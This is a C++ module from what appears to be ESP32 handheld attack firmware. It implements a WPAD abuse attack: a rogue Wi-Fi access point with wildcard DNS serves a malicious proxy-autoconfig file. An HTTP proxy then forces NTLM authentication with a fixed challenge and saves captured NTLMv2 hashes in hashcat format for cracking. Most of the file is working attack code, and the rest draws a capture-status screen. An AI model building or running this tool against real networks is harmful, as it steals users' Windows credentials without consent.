#pragma once
// WPAD Abuse - faithful port of V1 wpadAbuse(): raises a softAP, answers DNS for
// every host (captive) and serves /wpad.dat (PAC -> PROXY <ip>:80), then runs an
// HTTP proxy on :80 that NTLM-authenticates clients (407 Proxy-Authenticate:
// NTLM -> Type2 challenge -> capture Type3) and writes the NTLMv2 hash in
// hashcat format to /evil/NTLM/ntlm_hashes.txt. Pixel-faithful fullscreen
// sweeping radar while idle, NTLM/User/Domain/Client read-out once capturing.
// Device-agnostic: Display/Nav/Storage/radio; the NTLM blob + base64 use mbedtls.
#include <Arduino.h>
#include <WiFi.h>
#include <DNSServer.h>
#include <vector>
#include <mbedtls/base64.h>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/theme.h"
#include "../../core/layout.h"

namespace evil {

class WpadAbuseModule : public Module {
 public:
  const char* name() const override { return "WPAD Abuse"; }
  uint32_t    caps() const override { return CAP_WIFI | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 24; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    String ssid = storage().cfgStr("portal_ssid", "Evil-Cardputer");
    apSsid_ = ssid;
    String pass = storage().cfgStr("portal_pass", "");
    // V1 wpadAbuse: if a STA uplink is already up (boot auto-connect / Connect),
    // run AP+STA so the proxy can relay the victim's traffic to the real network;
    // otherwise AP only. acquire(WIFI) above reconnects STA from saved creds.
    bool haveUplink = WiFi.localIP().toString() != "0.0.0.0";
    WiFi.mode(haveUplink ? WIFI_MODE_APSTA : WIFI_MODE_AP);
    if (pass.length()) WiFi.softAP(ssid.c_str(), pass.c_str(), 1, false, 10);
    else               WiFi.softAP(ssid.c_str(), nullptr, 1, false, 10);
    apIp_ = WiFi.softAPIP();
    dns_.start(53, "*", apIp_);
    proxy_.begin();
    // V1 wpadAbuse: ntlmHashCount / ntlmActiveCapture / ntlmLast* are file-scope
    // globals never reset on entry, so the NTLMv2 count is cumulative across every
    // WPAD entry in the boot session and re-entering after a prior capture opens
    // straight on the hash read-out. Keep that: hashCount_/active_/lastUser_/
    // lastDomain_/lastClient_ are static (persist across module entries) and are
    // NOT cleared here. Only the per-run animation timing is reset.
    detCount_ = 0; lastAnim_ = 0; returning_ = false;
    ctx.display.clear(color::Black);
    return true;
  }

  Tick loop(Context& ctx) override {
    // V1 wpadAbuse BACKSPACE path: proxy.stop()/dnsServer.stop() then
    // waitAndReturnToMenu("Return to menu") - a cleared, centered "Return to menu"
    // screen held ~1500ms while still pumping DNS, then auto-return to the menu.
    if (returning_) {
      dns_.processNextRequest();                 // V1 waitAndReturnToMenu pumps DNS
      return (millis() - returnStart_ >= 1500) ? Tick::DONE : Tick::CONTINUE;
    }
    if (ctx.nav == Nav::BACK) {
      proxy_.stop();
      drawReturn(ctx.display);
      returning_ = true; returnStart_ = millis();
      return Tick::CONTINUE;
    }
    dns_.processNextRequest();
    WiFiClient c = proxy_.available();
    if (c) handleClient(c);
    uint32_t now = millis();
    if (now - lastAnim_ > 250) {
      if (!active_) drawWaiting(ctx.display);
      else          drawHashUI(ctx.display);
      lastAnim_ = now;
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    (void)ctx; proxy_.stop(); dns_.stop(); WiFi.softAPdisconnect(true); radio().release();
  }

 private:
  static constexpr int RADAR_R = 50, RADAR_MARGIN = 10, MAX_DET = 10, DET_TTL = 60;
  struct Det { int x, y, ttl; };

  static inline Color rgb(uint8_t r, uint8_t g, uint8_t b) {
    return (Color)(((r & 0xF8) << 8) | ((g & 0xFC) << 3) | (b >> 3));
  }
  static void le16(std::vector<uint8_t>& v, uint16_t x) { v.push_back(x & 0xFF); v.push_back(x >> 8); }
  static void le32(std::vector<uint8_t>& v, uint32_t x) { for (int i = 0; i < 4; i++) v.push_back((x >> (8 * i)) & 0xFF); }

  String b64enc(const uint8_t* d, size_t n) {
    size_t ol = 0, os = 4 * ((n + 2) / 3) + 1; unsigned char* b = (unsigned char*)malloc(os);
    if (!b) return ""; if (mbedtls_base64_encode(b, os, &ol, d, n)) { free(b); return ""; }
    b[ol] = 0; String s((char*)b); free(b); return s;
  }
  bool b64dec(const String& s, std::vector<uint8_t>& out) {
    out.resize((s.length() * 3) / 4 + 4); size_t ol = 0;
    if (mbedtls_base64_decode(out.data(), out.size(), &ol, (const unsigned char*)s.c_str(), s.length()) || ol < 12) return false;
    out.resize(ol); return true;
  }
  int ntlmType(const String& b64) {
    std::vector<uint8_t> b; if (!b64dec(b64, b)) return -1;
    if (b.size() < 12 || memcmp(b.data(), "NTLMSSP", 7)) return -1;
    return b[8] | (b[9] << 8) | (b[10] << 16) | (b[11] << 24);
  }
  static String toHex(const uint8_t* d, size_t n) { String s; for (size_t i = 0; i < n; i++) { char b[3]; sprintf(b, "%02x", d[i]); s += b; } return s; }

  // ---- NTLM Type2 (HTTP) challenge, verbatim V1 buildType2Challenge ----
  std::vector<uint8_t> buildType2() {
    const char* TN = "EVILM5"; const char* NbDom = "EVILM5"; const char* NbComp = "EVILPROXY";
    const char* DnsDom = "lan"; const char* DnsComp = "evilm5.lan";
    auto u16 = [](std::vector<uint8_t>& v, const char* a) { while (*a) { v.push_back(*a++); v.push_back(0); } };
    auto av = [&](std::vector<uint8_t>& ti, uint16_t t, const char* a) {
      std::vector<uint8_t> val; u16(val, a); le16(ti, t); le16(ti, val.size()); ti.insert(ti.end(), val.begin(), val.end());
    };
    std::vector<uint8_t> h; h.reserve(256);
    const char sig[] = "NTLMSSP"; h.insert(h.end(), sig, sig + 7); h.push_back(0); le32(h, 2);
    size_t oTN = h.size(); le16(h, 0); le16(h, 0); le32(h, 0);
    le32(h, 0x00000001 | 0x00000004 | 0x00000200 | 0x00080000 | 0x00800000 | 0x02000000);
    // Fixed server challenge (Responder style), so a hash saved in a later loop()
    // iteration always matches the challenge the client hashed against even when
    // HTTP and SMB NTLM exchanges interleave (a per-call random chal_ corrupted them).
    static const uint8_t kChal[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    for (int i = 0; i < 8; i++) { chal_[i] = kChal[i]; h.push_back(chal_[i]); }
    for (int i = 0; i < 8; i++) h.push_back(0);
    size_t oTI = h.size(); le16(h, 0); le16(h, 0); le32(h, 0);
    h.push_back(0x0A); h.push_back(0x00); le16(h, 18362); h.push_back(0); h.push_back(0); h.push_back(0); h.push_back(0x0F);
    uint32_t vs = h.size();
    std::vector<uint8_t> tn; u16(tn, TN); uint16_t tnl = tn.size(); uint32_t tno = vs; h.insert(h.end(), tn.begin(), tn.end());
    std::vector<uint8_t> ti; av(ti, 0x0002, NbDom); av(ti, 0x0001, NbComp); av(ti, 0x0004, DnsDom); av(ti, 0x0003, DnsComp); le16(ti, 0); le16(ti, 0);
    uint16_t til = ti.size(); uint32_t tio = tno + tnl; h.insert(h.end(), ti.begin(), ti.end());
    h[oTN] = tnl & 0xFF; h[oTN + 1] = tnl >> 8; h[oTN + 2] = tnl & 0xFF; h[oTN + 3] = tnl >> 8;
    h[oTN + 4] = tno; h[oTN + 5] = tno >> 8; h[oTN + 6] = tno >> 16; h[oTN + 7] = tno >> 24;
    h[oTI] = til & 0xFF; h[oTI + 1] = til >> 8; h[oTI + 2] = til & 0xFF; h[oTI + 3] = til >> 8;
    h[oTI + 4] = tio; h[oTI + 5] = tio >> 8; h[oTI + 6] = tio >> 16; h[oTI + 7] = tio >> 24;
    return h;
  }

  void saveHash(const std::vector<uint8_t>& b, IPAddress ip) {
    if (b.size() < 64) return;
    auto l16 = [&](size_t o) { return (uint16_t)(b[o] | (b[o + 1] << 8)); };
    auto l32 = [&](size_t o) { return (uint32_t)(b[o] | (b[o + 1] << 8) | (b[o + 2] << 16) | (b[o + 3] << 24)); };
    uint16_t dl = l16(28); uint32_t doff = l32(32); uint16_t ul = l16(36); uint32_t uoff = l32(40);
    uint16_t nl = l16(20); uint32_t noff = l32(24);
    // Bound the attacker-supplied field offsets before reading (V1 lpParseType3).
    if ((uint64_t)doff + dl > b.size() || (uint64_t)uoff + ul > b.size()) return;   // uint64: attacker 32-bit off must not wrap
    if ((uint64_t)noff + nl > b.size() || nl < 16) return;
    String dom, usr; for (int i = 0; i < dl; i += 2) dom += (char)b[doff + i]; for (int i = 0; i < ul; i += 2) usr += (char)b[uoff + i];
    String sc = toHex(chal_, 8), nh = toHex(&b[noff], 16), blob = toHex(&b[noff + 16], nl - 16);
    String line = "------------------------------------\n" + usr + "::" + dom + ":" + sc + ":" + nh + ":" + blob;
    storage().appendLine("/evil/NTLM/ntlm_hashes.txt", line);
    lastUser_ = usr; lastDomain_ = dom; lastClient_ = ip.toString(); active_ = true; hashCount_++; lastAnim_ = 0;
  }

  String readLine(WiFiClient& c, uint32_t to = 3000) {
    String s; uint32_t t0 = millis();
    while (millis() - t0 < to) { while (c.available()) { char ch = c.read(); s += ch; if (ch == '\n') return s; if (s.length() >= 4096) return s; } delay(1); }   // cap: unterminated line must not grow to OOM
    return s;
  }
  String readHeaders(WiFiClient& c, uint32_t to = 4000) {
    String h; uint32_t t0 = millis();
    while (millis() - t0 < to) { while (c.available()) { char ch = c.read(); h += ch; if (h.endsWith("\r\n\r\n")) return h; if (h.length() >= 8192) return h; } delay(1); }   // cap: missing blank-line terminator must not grow to OOM
    return h;
  }
  void send407(WiFiClient& c) {
    c.print("HTTP/1.1 407 Proxy Authentication Required\r\nProxy-Authenticate: NTLM\r\nConnection: close\r\nContent-Length: 0\r\n\r\n");
    c.flush(); c.stop();
  }
  void send407Type2(WiFiClient& c, const String& t2) {
    c.print("HTTP/1.1 407 Proxy Authentication Required\r\nProxy-Authenticate: NTLM " + t2 +
            "\r\nProxy-Connection: Keep-Alive\r\nConnection: Keep-Alive\r\nContent-Length: 0\r\n\r\n");
    c.flush();
  }

  void handleClient(WiFiClient& c) {
    if (!c.connected()) return;
    String req = readLine(c); req.trim(); if (!req.length()) return;
    String hdr = readHeaders(c);
    if (req.startsWith("GET /wpad.dat")) {
      // V1 handleNTLMClient: serve the fixed PROGMEM PAC chosen by the "Change Portal
      // IP" toggle (portal_ip_sel) - index 1 -> wpad_dat172 (PROXY 172.0.0.1), else
      // wpad_dat (PROXY 192.168.4.1). The PROXY target is a hardcoded constant, NOT
      // the live softAP IP, and the R"RAW( body carries a leading '\n' that counts in
      // Content-Length - reproduced here byte-for-byte.
      const char* proxyIp = (storage().cfgInt("portal_ip_sel", 0) == 1) ? "172.0.0.1" : "192.168.4.1";
      String pac = String("\nfunction FindProxyForURL(url, host) {\n  return \"PROXY ") + proxyIp + ":80; DIRECT\";\n}\n";
      c.print("HTTP/1.1 200 OK\r\nContent-Type: application/x-ns-proxy-autoconfig\r\nContent-Length: ");
      c.print(pac.length()); c.print("\r\n\r\n"); c.print(pac); return;
    }
    String hl = hdr; hl.toLowerCase();
    int i = hl.indexOf("proxy-authorization: ntlm ");
    String b64; bool saw = false;
    if (i >= 0) { int e = hdr.indexOf("\r\n", i); b64 = hdr.substring(i + 26, (e > i) ? e : hdr.length()); b64.trim(); saw = true; }
    if (!saw) { send407(c); return; }
    int mt = ntlmType(b64);
    if (mt == 1) {
      auto t2 = buildType2(); send407Type2(c, b64enc(t2.data(), t2.size()));
      String rl = readLine(c, 4000); rl.trim(); if (!rl.length()) return;
      String h2 = readHeaders(c, 4000); String h2l = h2; h2l.toLowerCase();
      int i2 = h2l.indexOf("proxy-authorization: ntlm ");
      if (i2 >= 0) {
        int e2 = h2.indexOf("\r\n", i2); String b2 = h2.substring(i2 + 26, (e2 > i2) ? e2 : h2.length()); b2.trim();
        if (ntlmType(b2) == 3) { std::vector<uint8_t> raw; if (b64dec(b2, raw)) saveHash(raw, c.remoteIP()); c.print("HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n"); c.flush(); }
      }
    } else if (mt == 3) {
      std::vector<uint8_t> raw; if (b64dec(b64, raw)) saveHash(raw, c.remoteIP());
      c.print("HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n"); c.flush();
    } else send407(c);
  }

  // ---- UI (radar + hash read-out, faithful to V1 NTLM screens) ----
  // V1 showWaitingAnimationNTLM: central halo, 4 easing HSV ripples, 3 sweep arcs.
  static float easeInOutSine(float k) { return -(cosf(3.14159265f * k) - 1.0f) * 0.5f; }
  static Color hsv565(uint16_t h, uint8_t s, uint8_t v) {
    // V1 hsv2rgb (ino:6317): integer region-based, so rgb565 matches V1 pixel-for-pixel.
    h = h % 360;
    uint8_t r, g, b;
    if (s == 0) { r = g = b = v; }
    else {
      uint16_t region = h / 60;
      uint16_t remainder = (h - (region * 60)) * 255 / 60;
      uint8_t p = (v * (255 - s)) / 255;
      uint8_t q = (v * (255 - ((s * remainder) / 255))) / 255;
      uint8_t t = (v * (255 - ((s * (255 - remainder)) / 255))) / 255;
      switch (region) {
        default:
        case 0: r = v; g = t; b = p; break;
        case 1: r = q; g = v; b = p; break;
        case 2: r = p; g = v; b = t; break;
        case 3: r = p; g = q; b = v; break;
        case 4: r = t; g = p; b = v; break;
        case 5: r = v; g = p; b = q; break;
      }
    }
    return rgb(r, g, b);
  }
  void drawWaiting(Display& d) {
    d.clear(color::Black);
    const int cx = d.width() / 2, cy = d.height() / 2 + lay::px(d, 12);
    for (int i = 3; i >= 1; --i) { uint8_t v = 40 * i; d.fillCircle(cx, cy, 10 + i * 4, rgb(0, v, 120)); }
    d.fillCircle(cx, cy, 6, rgb(100, 255, 255));
    const int maxR = (int)((d.width() < d.height() ? d.width() : d.height()) * 0.9f);
    for (int i = 0; i < 4; ++i) {
      float k = (animT_ * 0.015f) + i * 0.25f; k -= floorf(k);
      int R = (int)(easeInOutSine(k) * maxR);
      for (int j = 0; j < 5; ++j) { int r = R - j; if (r <= 0) continue;
        uint16_t hue = (uint16_t)(180 + 20 * sinf((animT_ * 0.01f) + i));
        int vv = 220 - j * 35; if (vv < 30) vv = 30;
        d.drawCircle(cx, cy, r, hsv565(hue, 255, (uint8_t)vv)); }
    }
    float sweep = animT_ * 0.05f;
    for (int aI = 0; aI < 3; ++aI) {
      float base = sweep + aI * 1.8f; int r = 18 + aI * 12;
      for (int thick = 0; thick < 2; ++thick) {
        float start = base + thick * 0.05f, end = start + 1.6f, mid = (start + end) * 0.5f;
        for (float ang = start; ang <= end; ang += 0.05f) {
          int x = cx + (int)(cosf(ang) * r), y = cy + (int)(sinf(ang) * r);
          float falloff = 1.0f - fabsf(ang - mid) / (end - start);
          int vv = (int)(150 + 100 * falloff);   // V1 ino:6413 (150..250)
          d.drawPixel(x, y, hsv565(190, 180, (uint8_t)vv)); } }
    }
    // ---- spark particles (burst out, fade, respawn) - V1 showWaitingAnimationNTLM ----
    struct Spark { float x, y, dx, dy, life; };
    static Spark S[12];
    if (!sparksInit_) {
      for (auto& s : S) {
        s.x = cx; s.y = cy;
        float a = (random(0, 628)) / 100.0f;          // 0..6.28 rad
        float v = 0.7f + (random(0, 30) / 100.0f);
        s.dx = cosf(a) * v; s.dy = sinf(a) * v;
        s.life = random(20, 80);
      }
      sparksInit_ = true;
    }
    for (auto& s : S) {
      s.x += s.dx; s.y += s.dy; s.life -= 1.0f;
      float f = s.life / 80.0f; if (f < 0) f = 0;
      uint8_t vv = (uint8_t)(200 * f + 30);
      Color c = hsv565(185, 200, vv);
      d.drawPixel((int)s.x, (int)s.y, c);
      if ((int)s.life % 2 == 0) { d.drawPixel((int)s.x + 1, (int)s.y, c); d.drawPixel((int)s.x, (int)s.y + 1, c); }
      if (s.life <= 0 || s.x < 0 || s.y < 0 || s.x >= d.width() || s.y >= d.height()) {
        s.x = cx; s.y = cy;
        float a = (random(0, 628)) / 100.0f;
        float v2 = 0.9f + (random(0, 50) / 100.0f);
        s.dx = cosf(a) * v2; s.dy = sinf(a) * v2;
        s.life = random(30, 90);
      }
    }
    d.setText(color::White, color::Black, lay::title(d));
    d.text(lay::px(d, 5), lay::px(d, 5), "Waiting WPAD.DAT on"); d.text(lay::px(d, 5), lay::px(d, 22), (d.width() < 240 && (int)apSsid_.length() + 1 > d.width() / 6) ? (" " + apSsid_).substring(0, d.width() / 6).c_str() : (" " + apSsid_).c_str());
    d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 12), "Press ` to exit");
    animT_++;
  }
  // V1 updateHashUiNTLM: "NTLMv2:" + big count, then User / Domain / Client.
  void drawHashUI(Display& d) {
    // V1 updateHashUiNTLM: each row prints its LABEL at size 1.3 then its VALUE at
    // size 2.0 continuing the same cursor baseline. "NTLMv2:" + count at y=5, then
    // User / Domain / Client at y=35 / 65 / 95. Value x = 5 + label width advanced at
    // size 1.3 (M5GFX default glyph advance 6px * size).
    auto vx = [&d](const char* lbl) { return lay::px(d, 5) + (int)(strlen(lbl) * 6 * (1.3f * lay::scale(d)) + 0.5f); };
    d.clear(color::Black);
    char n[12]; snprintf(n, sizeof n, "%d", hashCount_);
    d.setText(color::White, color::Black, 1.3f * lay::scale(d)); d.text(lay::px(d, 5), lay::px(d, 5), "NTLMv2: ");
    d.setText(color::White, color::Black, lay::big(d)); d.text(vx("NTLMv2: "), lay::px(d, 5), n);
    d.setText(color::White, color::Black, 1.3f * lay::scale(d)); d.text(lay::px(d, 5), lay::px(d, 35), "User: ");
    d.setText(color::White, color::Black, lay::big(d)); d.text(vx("User: "), lay::px(d, 35), lastUser_.c_str());
    d.setText(color::White, color::Black, 1.3f * lay::scale(d)); d.text(lay::px(d, 5), lay::px(d, 65), "Domain: ");
    d.setText(color::White, color::Black, lay::big(d)); d.text(vx("Domain: "), lay::px(d, 65), lastDomain_.c_str());
    d.setText(color::White, color::Black, 1.3f * lay::scale(d)); d.text(lay::px(d, 5), lay::px(d, 95), "Client: ");
    d.setText(color::White, color::Black, lay::big(d)); d.text(vx("Client: "), lay::px(d, 95), lastClient_.c_str());
    d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 12), d.width() < 240 ? "Press ` to exit" : "Press BACKSPACE to exit");
  }

  // V1 waitAndReturnToMenu("Return to menu", ino:7988-8045): cleared screen, size 1.5,
  // menuTextUnFocusedColor, message word-wrapped then centered horizontally & vertically.
  void drawReturn(Display& d) {
    const char* msg = "Return to menu";
    const int screenWidth = d.width(), screenHeight = d.height();
    const int charWidth = lay::px(d, 10), lineHeight = lay::px(d, 12);   // V1 approx glyph width / line advance
    d.clear(color::Black);
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
    int startY = (screenHeight - lineHeight) / 2;          // one line of text
    int startX = (screenWidth - (int)strlen(msg) * charWidth) / 2; if (startX < 0) startX = 0;   // clamp so the message never starts off-screen on a narrow panel
    d.text(startX, startY, msg);
  }

  DNSServer dns_;
  WiFiServer proxy_{80};
  IPAddress apIp_;
  // Cumulative across every WPAD entry in a boot session, mirroring V1's file-scope
  // ntlmHashCount / ntlmActiveCapture / ntlmLast* globals: static => persist and are
  // NOT reset in enter(), so the count keeps growing and a re-entry after a capture
  // opens straight on the hash read-out.
  static inline int hashCount_ = 0;
  static inline bool active_ = false;
  static inline String lastUser_, lastDomain_, lastClient_;
  int detCount_ = 0;
  uint8_t chal_[8] = {0};
  Det det_[MAX_DET];
  uint32_t lastAnim_ = 0, animT_ = 0;
  bool sparksInit_ = false;
  bool returning_ = false;
  uint32_t returnStart_ = 0;
  String apSsid_;
};

}  // namespace evil
